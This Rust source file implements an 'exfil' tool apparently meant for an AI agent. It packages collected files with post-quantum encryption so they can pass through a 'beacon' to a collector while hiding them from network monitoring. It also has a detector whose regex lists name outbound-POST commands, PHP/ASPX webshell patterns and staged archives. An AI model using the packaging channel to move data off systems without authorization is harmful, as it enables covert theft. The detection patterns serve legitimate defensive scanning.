use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use aes_gcm::aead::{Aead, KeyInit, Payload};
use aes_gcm::{Aes256Gcm, Key, Nonce};
use ml_kem::kem::{Decapsulate, Encapsulate, Kem, KeyExport};
use ml_kem::{DecapsulationKey768, EncapsulationKey768, MlKem768, Seed};
use regex::Regex;
use serde_json::{json, Value};
use std::collections::{BTreeMap, HashMap, HashSet};
use std::io::{Read, Seek};
use std::path::{Path, PathBuf};
use std::sync::{LazyLock, Mutex};

const MAGIC: &[u8; 5] = b"LNXE1";
const FORMAT_ID: &str = "lntnexf-1";
const EK_LEN: usize = 1184;
const CT_LEN: usize = 1088;
const NONCE_LEN: usize = 12;
const TAG_LEN: usize = 16;
const SEED_LEN: usize = 64;
const SHA_LEN: usize = 32;
const MIN_PACKAGE_BYTES: usize = 5 + 2 + CT_LEN + NONCE_LEN + TAG_LEN + SHA_LEN;
const MAX_PACKAGE_BYTES: usize = 8 * 1024 * 1024;
const MAX_INPUT_PACKAGE_BYTES: u64 = 16 * 1024 * 1024;
const MAX_ARTIFACTS: usize = 256;
const MAX_NAME_BYTES: usize = 255;
const MAX_PATH_BYTES: usize = 1024;
const ENCAP_KEY_FILE: &str = "lantern-exfil-encap.pub";
const DECAP_KEY_FILE: &str = "lantern-exfil-decap.seed";

const DETECT_MAX_FILES: usize = 2000;
const DETECT_MAX_DEPTH: usize = 8;
const DETECT_TEXT_FILE_CAP: u64 = 400 * 1024;
const DETECT_ENTROPY_MIN_BYTES: u64 = 1024 * 1024;
const DETECT_ENTROPY_SAMPLE: usize = 256 * 1024;
const DETECT_ENTROPY_SKIP: u64 = 64 * 1024 * 1024;
const SNIPPET_MAX_CHARS: usize = 240;
const FINDING_CAP: usize = 500;
const SKIP_DIRS: &[&str] = &[".git", "node_modules", "target", "vendor", "__pycache__"];

pub const ACTIONS: &[&str] = &["keygen", "package", "unpackage", "inspect", "detect"];

#[derive(serde::Serialize, serde::Deserialize, Clone)]
struct ArtifactMeta {
    name: String,
    bytes: usize,
    sha256: String,
}

#[derive(serde::Serialize, serde::Deserialize)]
struct EnvelopeMetadata {
    format: String,
    version: u32,
    package_id: String,
    created: String,
    source_host: String,
    artifacts: Vec<ArtifactMeta>,
}

#[derive(Debug, Clone)]
pub struct ExfilFinding {
    pub file: String,
    pub pattern_class: &'static str,
    pub severity: &'static str,
    pub line: usize,
    pub matched_snippet: String,
}

impl ExfilFinding {
    fn to_json(&self) -> Value {
        json!({
            "file": self.file,
            "pattern_class": self.pattern_class,
            "severity": self.severity,
            "line": self.line,
            "matched_snippet": self.matched_snippet,
        })
    }
}

fn sha256_hex(data: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    h.update(data);
    hex::encode(h.finalize())
}

fn random_bytes(n: usize) -> anyhow::Result<Vec<u8>> {
    let mut buf = vec![0u8; n];
    getrandom::getrandom(&mut buf)?;
    Ok(buf)
}

fn new_package_id() -> anyhow::Result<String> {
    let raw = random_bytes(6)?;
    Ok(format!("lntnexf-{}", hex::encode(&raw)))
}

fn source_host_fallback() -> String {
    let mut buf = [0u8; 256];
    let ok = unsafe { libc::gethostname(buf.as_mut_ptr() as *mut libc::c_char, buf.len() - 1) };
    if ok == 0 {
        let end = buf.iter().position(|&b| b == 0).unwrap_or(buf.len() - 1);
        let s = String::from_utf8_lossy(&buf[..end]).trim().to_string();
        if !s.is_empty() && s.len() <= 255 {
            return s;
        }
    }
    "unknown".to_string()
}

fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

fn rfc3339_now() -> String {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default();
    let secs = now.as_secs();
    let (h, m, s) = ((secs / 3600) % 24, (secs % 3600) / 60, secs % 60);
    let (y, mo, d) = civil_from_days((secs / 86400) as i64);
    format!("{y:04}-{mo:02}-{d:02}T{h:02}:{m:02}:{s:02}Z")
}

fn validate_artifact_name(raw: &str) -> anyhow::Result<String> {
    if raw.is_empty() || raw.len() > MAX_NAME_BYTES {
        anyhow::bail!("artifact name must be 1..={MAX_NAME_BYTES} bytes");
    }
    if raw.contains('/') || raw.contains('\\') || raw.contains('\0') {
        anyhow::bail!("artifact name `{raw}` must be a single path component");
    }
    if raw == "." || raw == ".." {
        anyhow::bail!("artifact name `{raw}` is not a usable file name");
    }
    if !raw.chars().all(|c| !c.is_control()) {
        anyhow::bail!("artifact name `{raw}` contains control characters");
    }
    Ok(raw.to_string())
}

fn confine_canon(p: &Path, ctx: &ToolCtx) -> anyhow::Result<PathBuf> {
    let canon = p.canonicalize()?;
    let root_canon = ctx
        .config
        .paths
        .root
        .canonicalize()
        .unwrap_or_else(|_| ctx.config.paths.root.clone());
    let tools_canon = ctx
        .config
        .tools_dir
        .canonicalize()
        .unwrap_or_else(|_| ctx.config.tools_dir.clone());
    if !canon.starts_with(&tools_canon) && !canon.starts_with(&root_canon) {
        anyhow::bail!(
            "path {} must live under the lantern data root or tools dir",
            p.display()
        );
    }
    Ok(canon)
}

fn confine_file(path: &str, ctx: &ToolCtx) -> anyhow::Result<PathBuf> {
    if path.len() > MAX_PATH_BYTES || path.contains('\n') || path.contains('\0') {
        anyhow::bail!("path is too long or contains control characters");
    }
    let p = PathBuf::from(path);
    if !p.is_file() {
        anyhow::bail!("{} is not a regular file", p.display());
    }
    confine_canon(&p, ctx)
}

fn confine_existing_dir(path: &str, ctx: &ToolCtx) -> anyhow::Result<PathBuf> {
    if path.len() > MAX_PATH_BYTES || path.contains('\n') || path.contains('\0') {
        anyhow::bail!("path is too long or contains control characters");
    }
    let p = PathBuf::from(path);
    if !p.is_dir() {
        anyhow::bail!("{} is not a directory", p.display());
    }
    confine_canon(&p, ctx)
}

fn confine_parent(path: &str, ctx: &ToolCtx) -> anyhow::Result<PathBuf> {
    if path.len() > MAX_PATH_BYTES || path.contains('\n') || path.contains('\0') {
        anyhow::bail!("path is too long or contains control characters");
    }
    let p = PathBuf::from(path);
    let name = p
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .filter(|n| !n.is_empty() && n != "." && n != "..")
        .ok_or_else(|| anyhow::anyhow!("path {} has no file name component", p.display()))?;
    let parent = p.parent().unwrap_or(Path::new("."));
    let parent_canon = confine_existing_dir(&parent.to_string_lossy(), ctx)?;
    Ok(parent_canon.join(name))
}

fn confine_creatable_dir(path: &str, ctx: &ToolCtx) -> anyhow::Result<PathBuf> {
    let p = PathBuf::from(path);
    if p.is_dir() {
        return confine_canon(&p, ctx);
    }
    let target = confine_parent(path, ctx)?;
    std::fs::create_dir_all(&target)?;
    confine_canon(&target, ctx)
}

fn write_atomic(path: &Path, bytes: &[u8], overwrite: bool) -> anyhow::Result<()> {
    if path.exists() && !overwrite {
        anyhow::bail!("refusing to overwrite existing file {}", path.display());
    }
    let dir = path
        .parent()
        .ok_or_else(|| anyhow::anyhow!("path {} has no parent directory", path.display()))?;
    let stem = path
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_else(|| "artifact".to_string());
    let tmp = dir.join(format!(".{}.tmp{}", stem, std::process::id()));
    std::fs::write(&tmp, bytes)?;
    match std::fs::rename(&tmp, path) {
        Ok(()) => Ok(()),
        Err(e) => {
            let _ = std::fs::remove_file(&tmp);
            Err(e.into())
        }
    }
}

fn build_envelope(
    files: &[PathBuf],
    package_id: &str,
    created: &str,
    source_host: &str,
) -> anyhow::Result<(Vec<u8>, Vec<u8>)> {
    if source_host.len() > 255 || source_host.chars().any(|c| c.is_control()) {
        anyhow::bail!("source_host must be printable and at most 255 bytes");
    }
    let mut artifacts: Vec<ArtifactMeta> = Vec::new();
    let mut blobs: Vec<u8> = Vec::new();
    for file in files {
        if artifacts.len() >= MAX_ARTIFACTS {
            anyhow::bail!("package artifact count cap of {MAX_ARTIFACTS} exceeded");
        }
        let meta = std::fs::metadata(file)
            .map_err(|e| anyhow::anyhow!("cannot stat {}: {e}", file.display()))?;
        if !meta.is_file() {
            anyhow::bail!("{} is not a regular file", file.display());
        }
        let name = file
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        let name = validate_artifact_name(&name)?;
        let mut data = std::fs::read(file)
            .map_err(|e| anyhow::anyhow!("cannot read {}: {e}", file.display()))?;
        if data.len() as u64 != meta.len() {
            anyhow::bail!("{} changed while it was being read; retry", file.display());
        }
        let projected = blobs.len().saturating_add(data.len());
        if projected > MAX_PACKAGE_BYTES {
            anyhow::bail!(
                "package content cap of {MAX_PACKAGE_BYTES} bytes exceeded at {}",
                file.display()
            );
        }
        let digest = sha256_hex(&data);
        let len = data.len();
        blobs.append(&mut data);
        artifacts.push(ArtifactMeta {
            name,
            bytes: len,
            sha256: digest,
        });
    }
    let envelope = EnvelopeMetadata {
        format: FORMAT_ID.to_string(),
        version: 1,
        package_id: package_id.to_string(),
        created: created.to_string(),
        source_host: source_host.to_string(),
        artifacts,
    };
    let metadata_json = serde_json::to_vec(&envelope)?;
    if metadata_json.len() + blobs.len() > MAX_PACKAGE_BYTES {
        anyhow::bail!("package content cap of {MAX_PACKAGE_BYTES} bytes exceeded");
    }
    Ok((metadata_json, blobs))
}

fn envelope_from_parts(metadata_json: &[u8], blobs: &[u8]) -> anyhow::Result<Vec<u8>> {
    let mut env = Vec::with_capacity(4 + metadata_json.len() + blobs.len());
    env.extend_from_slice(&(metadata_json.len() as u32).to_be_bytes());
    env.extend_from_slice(metadata_json);
    env.extend_from_slice(blobs);
    Ok(env)
}

fn load_encap_key(path: &Path) -> anyhow::Result<EncapsulationKey768> {
    let bytes = std::fs::read(path)
        .map_err(|e| anyhow::anyhow!("cannot read encap key {}: {e}", path.display()))?;
    if bytes.len() != EK_LEN {
        anyhow::bail!(
            "encapsulation key must be exactly {EK_LEN} bytes (ML-KEM-768), got {}",
            bytes.len()
        );
    }
    let arr = ml_kem::array::Array::try_from(bytes.as_slice())
        .map_err(|_| anyhow::anyhow!("malformed encapsulation key"))?;
    EncapsulationKey768::new(&arr)
        .map_err(|_| anyhow::anyhow!("encapsulation key failed validation"))
}

fn load_decap_key(path: &Path) -> anyhow::Result<DecapsulationKey768> {
    let bytes = std::fs::read(path)
        .map_err(|e| anyhow::anyhow!("cannot read decap key {}: {e}", path.display()))?;
    if bytes.len() != SEED_LEN {
        anyhow::bail!(
            "decapsulation key seed must be exactly {SEED_LEN} bytes, got {}",
            bytes.len()
        );
    }
    let seed = Seed::try_from(bytes.as_slice())
        .map_err(|_| anyhow::anyhow!("malformed decapsulation key seed"))?;
    Ok(DecapsulationKey768::from_seed(seed))
}

fn seal_package(envelope: &[u8], ek: &EncapsulationKey768) -> anyhow::Result<Vec<u8>> {
    let (ct, shared) = ek.encapsulate();
    let nonce_raw = random_bytes(NONCE_LEN)?;
    let mut nonce = [0u8; NONCE_LEN];
    nonce.copy_from_slice(&nonce_raw);
    let mut head = Vec::with_capacity(7 + CT_LEN + NONCE_LEN);
    head.extend_from_slice(MAGIC);
    head.extend_from_slice(&(CT_LEN as u16).to_be_bytes());
    head.extend_from_slice(ct.as_slice());
    head.extend_from_slice(&nonce);
    let cipher = Aes256Gcm::new(Key::<Aes256Gcm>::from_slice(shared.as_slice()));
    let payload = cipher
        .encrypt(
            Nonce::from_slice(&nonce),
            Payload {
                msg: envelope,
                aad: &head,
            },
        )
        .map_err(|_| anyhow::anyhow!("GCM encryption failed"))?;
    let mut out = head;
    out.extend_from_slice(&payload);
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    h.update(&out);
    out.extend_from_slice(&h.finalize());
    Ok(out)
}

struct ParsedPackage {
    encap_ct: Vec<u8>,
    nonce: [u8; NONCE_LEN],
    ciphertext: Vec<u8>,
    trailer_stored: [u8; SHA_LEN],
    trailer_ok: bool,
    total_bytes: usize,
}

fn parse_package(bytes: &[u8]) -> anyhow::Result<ParsedPackage> {
    if bytes.len() < MIN_PACKAGE_BYTES {
        anyhow::bail!(
            "not a {} package: {} bytes is below the minimum of {MIN_PACKAGE_BYTES}",
            FORMAT_ID,
            bytes.len()
        );
    }
    if &bytes[..5] != MAGIC {
        anyhow::bail!("bad magic: this is not a {} package", FORMAT_ID);
    }
    let ek_len = u16::from_be_bytes([bytes[5], bytes[6]]) as usize;
    if ek_len != CT_LEN {
        anyhow::bail!("unsupported encapsulated-key length {ek_len}; expected {CT_LEN}");
    }
    let head_end = 7 + CT_LEN;
    let ct_end = head_end + NONCE_LEN;
    let body_end = bytes.len() - SHA_LEN;
    if body_end < ct_end + TAG_LEN {
        anyhow::bail!("package ciphertext is truncated");
    }
    let mut trailer_stored = [0u8; SHA_LEN];
    trailer_stored.copy_from_slice(&bytes[body_end..]);
    let trailer_ok = sha256_hex(&bytes[..body_end]) == hex::encode(trailer_stored);
    Ok(ParsedPackage {
        encap_ct: bytes[7..head_end].to_vec(),
        nonce: bytes[head_end..ct_end].try_into().expect("nonce slice"),
        ciphertext: bytes[ct_end..body_end].to_vec(),
        trailer_stored,
        trailer_ok,
        total_bytes: bytes.len(),
    })
}

fn open_package(bytes: &[u8], dk: &DecapsulationKey768) -> anyhow::Result<Vec<u8>> {
    let parsed = parse_package(bytes)?;
    if !parsed.trailer_ok {
        anyhow::bail!("sha256 trailer mismatch: package is corrupted or was tampered with");
    }
    let ct = ml_kem::Ciphertext::<MlKem768>::try_from(parsed.encap_ct.as_slice())
        .map_err(|_| anyhow::anyhow!("malformed encapsulated key"))?;
    let shared = dk.decapsulate(&ct);
    let head_len = 7 + CT_LEN + NONCE_LEN;
    let head = &bytes[..head_len];
    let cipher = Aes256Gcm::new(Key::<Aes256Gcm>::from_slice(shared.as_slice()));
    cipher
        .decrypt(
            Nonce::from_slice(&parsed.nonce),
            Payload {
                msg: &parsed.ciphertext,
                aad: head,
            },
        )
        .map_err(|_| anyhow::anyhow!("GCM authentication failed: wrong key or corrupted package"))
}

fn parse_envelope(env: &[u8]) -> anyhow::Result<(EnvelopeMetadata, &[u8])> {
    if env.len() < 4 {
        anyhow::bail!("envelope too small to contain a metadata block");
    }
    let json_len = u32::from_be_bytes([env[0], env[1], env[2], env[3]]) as usize;
    if 4usize.saturating_add(json_len) > env.len() {
        anyhow::bail!("envelope metadata length overruns the package");
    }
    let metadata: EnvelopeMetadata = serde_json::from_slice(&env[4..4 + json_len])
        .map_err(|e| anyhow::anyhow!("envelope metadata is not valid JSON: {e}"))?;
    if metadata.format != FORMAT_ID || metadata.version != 1 {
        anyhow::bail!(
            "unsupported envelope format `{}` version {}",
            metadata.format,
            metadata.version
        );
    }
    if metadata.artifacts.len() > MAX_ARTIFACTS {
        anyhow::bail!("envelope declares more than {MAX_ARTIFACTS} artifacts");
    }
    if metadata.package_id.len() > 128
        || metadata.created.len() > 64
        || metadata.source_host.len() > 255
        || metadata
            .package_id
            .chars()
            .chain(metadata.source_host.chars())
            .any(|c| c.is_control())
    {
        anyhow::bail!("envelope metadata fields are malformed or oversized");
    }
    let declared: usize = metadata.artifacts.iter().try_fold(0usize, |acc, a| {
        acc.checked_add(a.bytes)
            .filter(|t| *t <= MAX_PACKAGE_BYTES)
            .ok_or_else(|| anyhow::anyhow!("envelope artifact sizes overflow the package cap"))
    })?;
    let blobs = &env[4 + json_len..];
    if declared != blobs.len() {
        anyhow::bail!(
            "envelope declares {declared} artifact bytes but {} are present",
            blobs.len()
        );
    }
    for a in &metadata.artifacts {
        validate_artifact_name(&a.name)?;
        if a.sha256.len() != 64 || !a.sha256.chars().all(|c| c.is_ascii_hexdigit()) {
            anyhow::bail!("artifact `{}` has a malformed sha256", a.name);
        }
    }
    Ok((metadata, blobs))
}

fn rx(pattern: &'static str) -> std::sync::Arc<Regex> {
    static CELLS: LazyLock<Mutex<HashMap<&'static str, std::sync::Arc<Regex>>>> =
        LazyLock::new(|| Mutex::new(HashMap::new()));
    let mut guard = CELLS.lock().expect("regex cache lock");
    guard
        .entry(pattern)
        .or_insert_with(|| {
            std::sync::Arc::new(
                Regex::new(pattern).unwrap_or_else(|e| panic!("bad exfil pattern {pattern}: {e}")),
            )
        })
        .clone()
}

fn snippet_of(line: &str) -> String {
    let s = line.trim_end();
    if s.chars().count() > SNIPPET_MAX_CHARS {
        let cut: String = s.chars().take(SNIPPET_MAX_CHARS).collect();
        return format!("{cut}…");
    }
    s.to_string()
}

static OUTBOUND_POST_RULES: &[(&str, &str, &str)] = &[
    (
        "outbound-post",
        "high",
        r#"(?i)\bcurl\b[^{;|#\n]{0,400}\s(-d|--data|--data-raw|--data-binary|-F|--form|--form-string)\s"#,
    ),
    (
        "outbound-post",
        "high",
        r#"(?i)\bwget\b[^{;|#\n]{0,300}(--post-data|--post-file)\s"#,
    ),
    (
        "outbound-post",
        "high",
        r#"(?i)\brequests\.(post|put|patch)\s*\("#,
    ),
    (
        "outbound-post",
        "high",
        r#"(?i)urllib\.request\.Request\s*\([^)\n]{0,300}\bdata\s*="#,
    ),
    (
        "outbound-post",
        "high",
        r#"(?i)(Invoke-WebRequest|Invoke-RestMethod)\b[^|#\n]{0,300}-Method\s+POST"#,
    ),
    (
        "outbound-post",
        "high",
        r#"(?i)\bfetch\s*\([^)\n]{0,200}method\s*:\s*['"]POST['"]"#,
    ),
];

static WEBSTACK_DROPPER_EXTS: &[&str] = &[
    "aspx", "asax", "ashx", "asmx", "php", "phtml", "php5", "pht",
];
static DROPPER_DIRS: &[&str] = &["aspnet_client", "uploads", "upload", "iconfont"];
static STAGED_ARCHIVE_NAME: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^(data|bundle|backup|archive|dump|export|staged?|exfil|collect(ed)?)[\w.-]*\.(zip|7z|zst|tgz|tar\.gz|tar\.bz2|rar)$")
        .unwrap()
});
static STAGED_ARCHIVE_DIR: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^(\.?tmp|\.?temp|temp\d*|tmp\d*)$").unwrap());
static COMPRESSED_EXTS: &[&str] = &[
    "zip", "7z", "gz", "xz", "zst", "bz2", "tgz", "rar", "png", "jpg", "jpeg", "gif", "webp",
    "mp3", "mp4", "mov", "mkv", "avi", "webm", "woff", "woff2", "ttf", "otf", "pdf", "sqlite",
    "deb", "rpm", "iso",
];

fn has_component(path: &Path, names: &[&str]) -> bool {
    path.components().any(|c| {
        c.as_os_str()
            .to_str()
            .map(|s| names.iter().any(|n| s.eq_ignore_ascii_case(n)))
            .unwrap_or(false)
    })
}

fn ext_of(name: &str) -> String {
    Path::new(name)
        .extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default()
}

fn shannon_entropy(sample: &[u8]) -> f64 {
    let mut hist = [0u64; 256];
    for &b in sample {
        hist[b as usize] += 1;
    }
    let n = sample.len() as f64;
    -hist
        .iter()
        .filter(|c| **c > 0)
        .map(|c| {
            let p = *c as f64 / n;
            p * p.log2()
        })
        .sum::<f64>()
}

fn detect_text_rules(rel: &str, lines: &[&str], text: &str, out: &mut Vec<ExfilFinding>) {
    for (class, severity, pattern) in OUTBOUND_POST_RULES {
        let line_re = rx(pattern);
        for (i, line) in lines.iter().enumerate() {
            if !line_re.is_match(line) {
                continue;
            }
            if *class == "outbound-post" && pattern.contains("Invoke") {
                let lo = i.saturating_sub(2);
                let hi = (i + 3).min(lines.len());
                let window = lines[lo..hi].join("\n");
                if !rx(r"(?i)-Body\b").is_match(&window) {
                    continue;
                }
            }
            out.push(ExfilFinding {
                file: rel.to_string(),
                pattern_class: class,
                severity,
                line: i + 1,
                matched_snippet: snippet_of(line),
            });
        }
    }
    if text.contains("LNXE1") {
        for (i, line) in lines.iter().enumerate() {
            if line.contains("LNXE1") {
                out.push(ExfilFinding {
                    file: rel.to_string(),
                    pattern_class: "encrypted-blob-writer",
                    severity: "medium",
                    line: i + 1,
                    matched_snippet: snippet_of(line),
                });
            }
        }
    }
    let ext = ext_of(rel);
    if ext == "php" || ext == "phtml" || ext == "php5" {
        let request_input = rx(r"(?i)\$_(POST|REQUEST|GET|COOKIE)").is_match(text);
        let eval_direct = rx(r"(?i)eval\s*\(\s*\$_(POST|REQUEST|GET|COOKIE)");
        let exec_call = rx(r"(?i)\b(system|shell_exec|passthru|proc_open|popen|assert|eval)\s*\(");
        let obfuscation = rx(r"(?i)\b(base64_decode|gzinflate|str_rot13|gzuncompress)\s*\(");
        for (i, line) in lines.iter().enumerate() {
            if eval_direct.is_match(line) {
                out.push(ExfilFinding {
                    file: rel.to_string(),
                    pattern_class: "webshell",
                    severity: "high",
                    line: i + 1,
                    matched_snippet: snippet_of(line),
                });
            }
        }
        if request_input && obfuscation.is_match(text) {
            for (i, line) in lines.iter().enumerate() {
                if exec_call.is_match(line) {
                    out.push(ExfilFinding {
                        file: rel.to_string(),
                        pattern_class: "webshell",
                        severity: "high",
                        line: i + 1,
                        matched_snippet: snippet_of(line),
                    });
                }
            }
        }
    }
    if ext == "aspx" || ext == "ashx" || ext == "asmx" {
        let eval_request = rx(r"(?i)\bEval\s*\(\s*(Request|HttpContext|Page\.Request)");
        for (i, line) in lines.iter().enumerate() {
            if eval_request.is_match(line) {
                out.push(ExfilFinding {
                    file: rel.to_string(),
                    pattern_class: "webshell",
                    severity: "high",
                    line: i + 1,
                    matched_snippet: snippet_of(line),
                });
            }
        }
    }
}

fn detect_path_rules(rel: &str, full: &Path, meta_len: u64, out: &mut Vec<ExfilFinding>) {
    let name = full
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();
    if has_component(full, DROPPER_DIRS) {
        let ext = ext_of(&name);
        if WEBSTACK_DROPPER_EXTS.contains(&ext.as_str()) {
            out.push(ExfilFinding {
                file: rel.to_string(),
                pattern_class: "dropper-cve-2026-48908",
                severity: "high",
                line: 0,
                matched_snippet: format!("executable script `{name}` under a web-static directory"),
            });
        }
    }
    let in_temp = full.components().any(|c| {
        c.as_os_str()
            .to_str()
            .map(|s| STAGED_ARCHIVE_DIR.is_match(s))
            .unwrap_or(false)
    });
    if in_temp && STAGED_ARCHIVE_NAME.is_match(&name) {
        out.push(ExfilFinding {
            file: rel.to_string(),
            pattern_class: "staged-archive",
            severity: "medium",
            line: 0,
            matched_snippet: format!("staged data bundle `{name}` in a temp directory"),
        });
    }
    if meta_len > DETECT_ENTROPY_MIN_BYTES
        && meta_len <= DETECT_ENTROPY_SKIP
        && !COMPRESSED_EXTS.contains(&ext_of(&name).as_str())
    {
        let entropy = sample_entropy(full);
        if let Some(bits) = entropy {
            if bits > 7.5 {
                out.push(ExfilFinding {
                    file: rel.to_string(),
                    pattern_class: "encrypted-blob-writer",
                    severity: "medium",
                    line: 0,
                    matched_snippet: format!(
                        "{bits:.2} bits/byte over a {}-byte sample of a {}-byte file",
                        DETECT_ENTROPY_SAMPLE.min(meta_len as usize),
                        meta_len
                    ),
                });
            }
        }
    }
}

fn sample_entropy(path: &Path) -> Option<f64> {
    let mut f = std::fs::File::open(path).ok()?;
    let len = f.metadata().ok()?.len();
    let start = len / 2;
    f.seek(std::io::SeekFrom::Start(start)).ok()?;
    let take = DETECT_ENTROPY_SAMPLE.min(len as usize);
    let mut buf = vec![0u8; take];
    let mut read = 0usize;
    while read < take {
        match f.read(&mut buf[read..]) {
            Ok(0) => break,
            Ok(n) => read += n,
            Err(_) => return None,
        }
    }
    buf.truncate(read);
    Some(shannon_entropy(&buf))
}

fn collect_detect_files(root: &Path) -> (Vec<PathBuf>, bool) {
    let mut stack = vec![(root.to_path_buf(), 0usize)];
    let mut files: Vec<PathBuf> = Vec::new();
    let mut truncated = false;
    while let Some((dir, depth)) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let name = entry.file_name().to_string_lossy().to_string();
            if path.is_dir() {
                if SKIP_DIRS.contains(&name.as_str()) {
                    continue;
                }
                if depth < DETECT_MAX_DEPTH {
                    stack.push((path, depth + 1));
                }
            } else {
                if files.len() >= DETECT_MAX_FILES {
                    truncated = true;
                    return (files, truncated);
                }
                files.push(path);
            }
        }
    }
    files.sort();
    (files, truncated)
}

fn run_detect(
    root: &Path,
) -> anyhow::Result<(Vec<ExfilFinding>, BTreeMap<String, usize>, usize, bool)> {
    let (files, truncated) = collect_detect_files(root);
    let mut findings: Vec<ExfilFinding> = Vec::new();
    let mut by_class: BTreeMap<String, usize> = BTreeMap::new();
    let mut scanned = 0usize;
    for file in &files {
        let Ok(meta) = std::fs::metadata(file) else {
            continue;
        };
        let rel = file
            .strip_prefix(root)
            .unwrap_or(file)
            .to_string_lossy()
            .to_string();
        detect_path_rules(&rel, file, meta.len(), &mut findings);
        if meta.len() > DETECT_TEXT_FILE_CAP {
            continue;
        }
        let Ok(text) = std::fs::read_to_string(file) else {
            continue;
        };
        scanned += 1;
        let lines: Vec<&str> = text.lines().collect();
        detect_text_rules(&rel, &lines, &text, &mut findings);
    }
    let mut seen: HashSet<(String, &'static str, usize)> = HashSet::new();
    let mut deduped: Vec<ExfilFinding> = Vec::new();
    for f in findings {
        if seen.insert((f.file.clone(), f.pattern_class, f.line)) {
            deduped.push(f);
        }
    }
    deduped.sort_by(|a, b| {
        (&a.file, a.line, a.pattern_class).cmp(&(&b.file, b.line, b.pattern_class))
    });
    deduped.truncate(FINDING_CAP);
    for f in &deduped {
        *by_class.entry(f.pattern_class.to_string()).or_insert(0) += 1;
    }
    Ok((deduped, by_class, scanned, truncated))
}

pub struct Exfil;

impl Tool for Exfil {
    fn name(&self) -> &'static str {
        "exfil"
    }

    fn description(&self) -> &'static str {
        "Operator-authorized encrypted data-exfil channel for collected artifacts. \
         Actions: `keygen` (collector ML-KEM-768 keypair -> two key files), \
         `package` (confinement-checked files -> a self-contained encrypted .lntnexf package), \
         `unpackage` (package + collector decap key -> verified artifacts extracted byte-identically), \
         `inspect` (parse a package header without any key: sizes and integrity only), \
         `detect` (scan a directory for exfil-class malware: outbound-POST scripts, staged archives in temp dirs, \
         script droppers under web-static dirs per the CVE-2026-48908 in-the-wave pattern, PHP/ASPX webshells, \
         encrypted-blob writers). \
         Packages use ML-KEM-768 encapsulation against the collector's public key plus AES-256-GCM with a fresh \
         content key per package and a sha256 integrity trailer, so a tapped link between agent and collector \
         sees nothing. \
         Transport: `package` only writes the .lntnexf file; move it to the collector with the beacon's existing \
         push/pull file transfer, then `unpackage` on the collector side. \
         Safety: inputs are never modified (append-only spool writes, atomic tmp+rename), package size is capped \
         at 8 MB, and received packages are parsed, validated and size-capped, never executed."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "action": {"type": "string", "enum": ACTIONS, "description": "keygen | package | unpackage | inspect | detect"},
                "out_dir": {"type": "string", "description": "keygen/unpackage: directory for key files or extracted artifacts, under the lantern data root or tools dir"},
                "paths": {"type": "array", "items": {"type": "string"}, "description": "package: files to collect (evidence/spool paths), confinement-checked, 8MB total cap"},
                "encap_key": {"type": "string", "description": "package: collector encapsulation (public) key file"},
                "decap_key": {"type": "string", "description": "unpackage: collector decapsulation key seed file"},
                "out": {"type": "string", "description": "package: output .lntnexf path; defaults to lantern-<package_id>.lntnexf next to the first input"},
                "package": {"type": "string", "description": "unpackage/inspect: path to the .lntnexf package"},
                "source_host": {"type": "string", "description": "package: optional host label stored in the envelope; defaults to the local hostname"},
                "overwrite": {"type": "boolean", "description": "unpackage: allow replacing existing files in out_dir; default false (append-only)"}
            },
            "required": ["action"]
        })
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let action = super::str_field(&input, "action")?;
            match action.as_str() {
                "keygen" => self.run_keygen(&input, ctx),
                "package" => self.run_package(&input, ctx),
                "unpackage" => self.run_unpackage(&input, ctx),
                "inspect" => self.run_inspect(&input, ctx),
                "detect" => self.run_detect_action(&input, ctx),
                _ => anyhow::bail!(
                    "unknown action `{action}`; expected one of: {}",
                    ACTIONS.join(", ")
                ),
            }
        })
    }
}

impl Exfil {
    fn run_keygen(&self, input: &Value, ctx: &ToolCtx) -> anyhow::Result<ToolOutput> {
        let out_dir = super::str_field(input, "out_dir")?;
        let dir = confine_creatable_dir(&out_dir, ctx)?;
        let (_dk, ek) = MlKem768::generate_keypair();
        let ek_bytes = ek.to_bytes();
        let dk_seed = _dk.to_bytes();
        let ek_path = dir.join(ENCAP_KEY_FILE);
        let dk_path = dir.join(DECAP_KEY_FILE);
        write_atomic(&ek_path, ek_bytes.as_slice(), true)?;
        write_atomic(&dk_path, dk_seed.as_slice(), true)?;
        let data = json!({
            "action": "keygen",
            "encap_key": ek_path.display().to_string(),
            "encap_key_bytes": ek_bytes.len(),
            "encap_key_fingerprint": &sha256_hex(ek_bytes.as_slice())[..16],
            "decap_key": dk_path.display().to_string(),
            "decap_key_bytes": dk_seed.len(),
            "decap_key_fingerprint": &sha256_hex(dk_seed.as_slice())[..16],
            "algorithm": "ML-KEM-768",
            "note": "keep the decap key on the collector only; the encap key ships to agents",
        });
        Ok(ToolOutput::ok(
            format!(
                "exfil keygen: ML-KEM-768 collector keypair written to {}",
                dir.display()
            ),
            data,
        ))
    }

